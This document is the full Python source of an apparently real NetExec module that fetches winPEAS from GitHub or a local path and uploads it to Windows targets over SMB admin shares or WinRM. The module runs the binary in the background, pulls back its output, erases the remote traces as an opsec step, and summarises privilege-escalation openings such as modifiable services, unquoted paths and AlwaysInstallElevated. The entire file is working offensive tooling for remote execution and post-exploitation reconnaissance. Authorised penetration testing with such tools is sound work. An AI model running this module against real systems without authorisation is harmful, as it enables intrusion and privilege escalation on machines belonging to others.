# nxc/modules/winpeas.py
# Author: Gabriel Won-Held — https://github.com/gabrielwonheld
# License: BSD-2 (to match NetExec)

import os
import re
import time
import urllib.error
import urllib.request

from nxc.helpers.misc import CATEGORY

_ANSI = re.compile(r"\x1b\[([0-9;]*)m")


class NXCModule:
    name = "winpeas"
    description = "Upload and run winPEAS, pull the output back and highlight the findings"
    supported_protocols = ["smb", "winrm"]
    opsec_safe = False
    multiple_hosts = True
    category = CATEGORY.PRIVILEGE_ESCALATION

    PEASS_LATEST = (
        "https://github.com/peass-ng/PEASS-ng/releases/latest/download/winPEASany.exe"
    )

    _STABLE_CYCLES = 2

    def options(self, context, module_options):
        """
        BINARY    Local path to winPEASany.exe. If empty, the latest PEASS-ng release is downloaded.
        ARGS      winPEAS arguments (e.g. "systeminfo userinfo"). Default: full run.
        RPATH     Remote staging dir (SMB mode), absolute with drive letter. Default: C:\\Windows\\Temp
        OUTDIR    Local directory for the per-host raw log. Default: ~/.nxc/logs
        CLEANUP   Delete the remote exe and out.txt when done. Default: True
        MAXPERSEC Cap of red lines shown per section in the summary ([!] alerts don't count). Default: 8
        SUPPRESS  Comma-separated section-name substrings to suppress (show the count only). Default: "Listening Ports"
        ADMINONLY Drop summary ACL lines that only grant access to Admin/SYSTEM (no privesc value). Default: True
        MAXWAIT   Max seconds to wait for winPEAS to finish (out.txt to stabilize). Default: 600
        POLL      Interval (s) between out.txt checks; winPEAS is "done" after 2xPOLL with no growth. Default: 15
        """
        self.binary = module_options.get("BINARY")
        self.args = module_options.get("ARGS", "")
        self.rpath = module_options.get("RPATH", "C:\\Windows\\Temp").rstrip("\\")
        drive, _, tail = self.rpath.partition(":")
        self.share = f"{drive}$"
        self.tmp_share = tail + "\\"
        self.outdir = os.path.expanduser(module_options.get("OUTDIR", "~/.nxc/logs"))
        self.cleanup = str(module_options.get("CLEANUP", "true")).lower() == "true"
        self.cap = int(module_options.get("MAXPERSEC", 8))
        self.suppress = [s.strip() for s in
                         module_options.get("SUPPRESS", "Listening Ports").split(",") if s.strip()]
        self.adminonly = str(module_options.get("ADMINONLY", "true")).lower() == "true"
        self.maxwait = int(module_options.get("MAXWAIT", 600))
        self.poll = int(module_options.get("POLL", 15))
        self._payload = None

    def _ensure_binary(self, context):
        if self._payload is not None:
            return True
        if self.binary:
            try:
                with open(self.binary, "rb") as fh:
                    self._payload = fh.read()
            except OSError as e:
                context.log.fail(f"Could not read BINARY {self.binary}: {e}")
                return False
            context.log.display(f"Using local winPEAS: {self.binary} ({len(self._payload)} bytes)")
        else:
            context.log.display("BINARY not set — downloading winPEASany.exe from PEASS-ng")
            try:
                self._payload = urllib.request.urlopen(self.PEASS_LATEST, timeout=60).read()
            except (urllib.error.URLError, TimeoutError, OSError) as e:
                context.log.fail(f"Download of winPEAS failed: {e}. "
                                 "Set BINARY=/path/to/winPEASany.exe to use a local copy.")
                return False
            if not self._payload:
                context.log.fail("Download of winPEAS returned 0 bytes.")
                self._payload = None
                return False
            context.log.display(f"winPEAS downloaded ({len(self._payload)} bytes)")
        return True

    def _segments(self, line):
        """Split the line into (active_color_code, text) pairs, in order."""
        out, pos, cur = [], 0, ""
        for m in _ANSI.finditer(line):
            chunk = line[pos:m.start()]
            if chunk:
                out.append((cur, chunk))
            cur, pos = m.group(1), m.end()
        if line[pos:]:
            out.append((cur, line[pos:]))
        return out

    _BOXCHARS = set("═━─╔╗╚╝║╠╣╦╩╬╓╙╒╘ ")
    _BOX_RE = re.compile(r"[═━─╔╗╚╝║╠╣╦╩╬╓╙╒╘]+")
    _TTP_RE = re.compile(r"\s*\([T0-9.,\s]+\)\s*$")

    _BANNER = ("hacktricks", "@hacktricks", "SirBroccoli",
               "Do you like PEASS", "Learn Cloud Hacking", "Respect on HTB")

    _HIGHLIGHTS = (
        "No AV was detected", "LSA Protection is not enabled",
        "CredentialGuard is not enabled", "Secure Boot: disabled",
        "LAPS not installed", "EnableLUA", "AlwaysInstallElevated",
        "YOU CAN MODIFY THIS SERVICE", "YOU CAN MODIFY OR START/STOP",
        "Unquoted and Space detected", "No quotes and Space detected",
        "NTLM relay might be possible", "cachedlogonscount", "Unattend",
    )

    _PERM_RE = re.compile(r"\[(?:Allow|Deny)")
    _LOWPRIV_RE = re.compile(
        r"(?:Everyone|Users|Interactive|NT AUTHORITY|Domain Users|"
        r"S-1-1-0|S-1-5-11|S-1-5-4|S-1-5-32-545)\s*\[(?:Allow|Deny)")

    def _title(self, clean):
        """Section name from the header: strip box-drawing and the trailing TTPs."""
        t = self._BOX_RE.sub(" ", clean.split("╣")[-1])
        t = self._TTP_RE.sub("", t)
        return t.strip() or "(section)"

    def _parse_findings(self, context, raw):
        """
        Built-in parser (no external dependency — no peas2json needed).

        On a fully-enumerated DC, red != critical (winPEAS paints ACLs, normal
        file perms and thousands of ports red). Three tiers:
          ALERTS     -> '[!]' lines (actionable, all shown)
          HIGHLIGHTS -> high-signal phrases without '[!]' (_HIGHLIGHTS)
          SUMMARY    -> the rest of the red, per section, capped (MAXPERSEC)
        Filters: skips the banner (start AND end) and suppresses inventory
        sections (SUPPRESS).
        """
        started, section = False, "(no section)"
        groups, order = {}, []
        alerts, highs = [], []

        for line in raw.splitlines():
            clean = _ANSI.sub("", line).rstrip("\r\n ")
            if not clean:
                continue

            if not started:
                if "╣" in clean:
                    started = True
                elif "Indicates links" in clean:
                    started = True
                    continue
                else:
                    continue

            if "╣" in clean:
                section = self._title(clean)
                continue
            if set(clean) <= self._BOXCHARS:
                continue
            if any(b in clean for b in self._BANNER):
                continue
            if not any(code == "1;31" and t.strip() for code, t in self._segments(line)):
                continue

            if "[!]" in clean:
                alerts.append((section, clean))
            elif any(h in clean for h in self._HIGHLIGHTS):
                highs.append((section, clean))
            else:
                if self.adminonly and self._PERM_RE.search(clean) \
                        and not self._LOWPRIV_RE.search(clean):
                    continue
                g = groups.get(section)
                if g is None:
                    g = groups[section] = {}
                    order.append(section)
                g[clean] = g.get(clean, 0) + 1

        if not (alerts or highs or groups):
            context.log.display("No red findings — check the full raw log")
            return

        def _dump(header, items):
            context.log.success(header)
            last = None
            for sec, clean in items:
                if sec != last:
                    context.log.display(f"  ── {sec} ──")
                    last = sec
                context.log.highlight(f"    {clean}")

        if alerts:
            _dump(f"[!] {len(alerts)} actionable ALERT(s):", alerts)
        if highs:
            _dump(f"[*] {len(highs)} high-signal HIGHLIGHT(s):", highs)

        def _suppressed(sec):
            return any(s.lower() in sec.lower() for s in self.suppress)

        shown = sum(len(v) for sec, v in groups.items() if not _suppressed(sec))
        if groups:
            context.log.display(f"+ {shown} other red line(s) (cap {self.cap}/section):")
            for sec in order:
                items = list(groups[sec].items())
                if _suppressed(sec):
                    context.log.display(f"  ── {sec} ── ({len(items)}) [suppressed]")
                    continue
                context.log.display(f"  ── {sec} ── ({len(items)})")
                for clean, n in items[:self.cap]:
                    context.log.highlight(f"    {clean}" + (f"  (x{n})" if n > 1 else ""))
                if len(items) > self.cap:
                    context.log.display(f"    ... +{len(items) - self.cap} (see raw log)")

    def _remote_size(self, connection, path):
        """File size on the share, or None if it doesn't exist yet."""
        try:
            items = connection.conn.listPath(self.share, path)
            return items[0].get_filesize() if items else None
        except Exception:
            return None

    def _wait_for_output(self, context, connection, path):
        """
        winPEAS is too long for wmiexec's output polling. Instead of waiting on
        the exec, we fire it in the background and watch out.txt: once it exists
        and stops growing for _STABLE_CYCLES cycles, winPEAS has finished.
        """
        waited, last, stable = 0, -1, 0
        while waited < self.maxwait:
            time.sleep(self.poll)
            waited += self.poll
            size = self._remote_size(connection, path)
            if size is None:
                context.log.debug(f"out.txt not there yet ({waited}s)")
                continue
            if size == last and size > 0:
                stable += 1
                if stable >= self._STABLE_CYCLES:
                    context.log.display(f"winPEAS finished (out.txt {size} bytes in ~{waited}s)")
                    return True
            else:
                stable, last = 0, size
                context.log.display(f"winPEAS running... out.txt {size} bytes ({waited}s)")
        return last > 0

    def _stage_paths(self, connection):
        """Per-host local temp paths so concurrent hosts don't clobber each other."""
        tag = re.sub(r"[^A-Za-z0-9_.-]", "_", str(getattr(connection, "host", "host")))
        return f"/tmp/_wp_stage_{tag}.exe", f"/tmp/_wp_out_{tag}.txt"

    def deliver_and_run_smb(self, context, connection):
        """
        Default delivery (disk), real nxc SMB API (handlekatz pattern):
        putFile / execute / getFile / deleteFile.

        Key point: winPEAS is slow, so we fire it in the background (start /b,
        get_output=False) and POLL out.txt until it stabilizes, instead of
        blocking the exec waiting for output (which breaks wmiexec).
        """
        remote_exe = self.tmp_share + "wp.exe"
        remote_out = self.tmp_share + "out.txt"
        local_stage, local_out = self._stage_paths(connection)

        context.log.display(f"Uploading winPEAS -> \\\\{self.share}{remote_exe}")
        with open(local_stage, "wb") as fh:
            fh.write(self._payload)
        try:
            with open(local_stage, "rb") as fh:
                connection.conn.putFile(self.share, remote_exe, fh.read)
        except Exception as e:
            context.log.fail(f"Upload to {self.share} failed: {e}")
            return ""

        cmd = f'cd /d {self.rpath} && start /b "" wp.exe log {self.args}'.strip()
        context.log.display("Firing winPEAS in the background...")
        connection.execute(cmd, False)

        raw = b""
        if self._wait_for_output(context, connection, remote_out):
            try:
                with open(local_out, "wb") as fh:
                    connection.conn.getFile(self.share, remote_out, fh.write)
                with open(local_out, "rb") as fh:
                    raw = fh.read()
            except Exception as e:
                context.log.fail(f"Failed to download out.txt: {e}")
        else:
            context.log.fail(f"out.txt did not appear within {self.maxwait}s. "
                             "Try --exec-method atexec, or raise MAXWAIT.")

        if self.cleanup:
            for name in (remote_exe, remote_out):
                try:
                    connection.conn.deleteFile(self.share, name)
                except Exception as e:
                    context.log.fail(f"[OPSEC] cleanup of {name} failed: {e}")
        for p in (local_stage, local_out):
            try:
                os.remove(p)
            except OSError:
                pass

        return raw.decode(errors="replace")

    def _deliver_winrm(self, context, connection):
        """
        WinRM mode: runs in the USER's context (works for non-admin users in the
        Remote Management Users group). Uses the winrm protocol's own
        put_file / get_file — no C$, no HTTP server, no cradle. Delivers to the
        user's %TEMP%, which they can write to.
        """
        tmp = ""
        try:
            out = connection.execute("$env:TEMP", True, shell_type="powershell") or ""
            tmp = out.strip().splitlines()[-1].strip() if out.strip() else ""
        except Exception:
            pass
        if not tmp:
            context.log.debug("Could not resolve %TEMP%; falling back to C:\\Windows\\Temp "
                              "(a non-admin user may not be able to write there)")
            tmp = "C:\\Windows\\Temp"
        remote_exe = f"{tmp}\\wp.exe"
        remote_out = f"{tmp}\\out.txt"
        local_stage, local_out = self._stage_paths(connection)

        with open(local_stage, "wb") as fh:
            fh.write(self._payload)
        context.log.display(f"Uploading winPEAS -> {remote_exe} (winrm)")
        try:
            connection.put_file(local_stage, remote_exe)
        except AttributeError:
            context.log.fail("Your nxc's winrm protocol has no put_file (older version). "
                             "Upgrade with: pipx upgrade netexec")
            return ""
        except Exception as e:
            context.log.fail(f"winrm upload failed: {e}")
            return ""

        context.log.display("Running winPEAS via winrm/powershell (may take several minutes)...")
        connection.execute(f'Set-Location "{tmp}"; & "{remote_exe}" log {self.args}'.strip(),
                           True, shell_type="powershell")

        raw = b""
        try:
            connection.get_file(remote_out, local_out)
            with open(local_out, "rb") as fh:
                raw = fh.read()
        except Exception as e:
            context.log.fail(f"Failed to download out.txt via winrm: {e}")

        if self.cleanup:
            try:
                connection.execute(f'Remove-Item -Force "{remote_exe}","{remote_out}" '
                                   "-ErrorAction SilentlyContinue", False, shell_type="powershell")
            except Exception as e:
                context.log.fail(f"[OPSEC] winrm cleanup failed: {e}")
        for p in (local_stage, local_out):
            try:
                os.remove(p)
            except OSError:
                pass

        return raw.decode(errors="replace")

    def _handle_output(self, context, connection, raw):
        if not raw:
            return
        os.makedirs(self.outdir, exist_ok=True)
        logfile = os.path.join(self.outdir, f"winpeas_{connection.host}.txt")
        with open(logfile, "w", errors="replace") as fh:
            fh.write(raw)
        context.log.success(f"winPEAS output saved: {logfile}")
        self._parse_findings(context, raw)
        context.log.success(f"Full winPEAS log saved: {logfile}")

    def on_admin_login(self, context, connection):
        if getattr(connection.args, "protocol", "smb") != "smb":
            return
        if not self._ensure_binary(context):
            return
        raw = self.deliver_and_run_smb(context, connection)
        self._handle_output(context, connection, raw)

    def on_login(self, context, connection):
        proto = getattr(connection.args, "protocol", "smb")
        if proto == "winrm":
            if not self._ensure_binary(context):
                return
            raw = self._deliver_winrm(context, connection)
            self._handle_output(context, connection, raw)
        elif proto == "smb" and not getattr(connection, "admin_privs", False):
            context.log.display("winpeas (smb) needs admin on the target. Without admin, "
                                "run it in the user's context via winrm: nxc winrm ... -M winpeas")
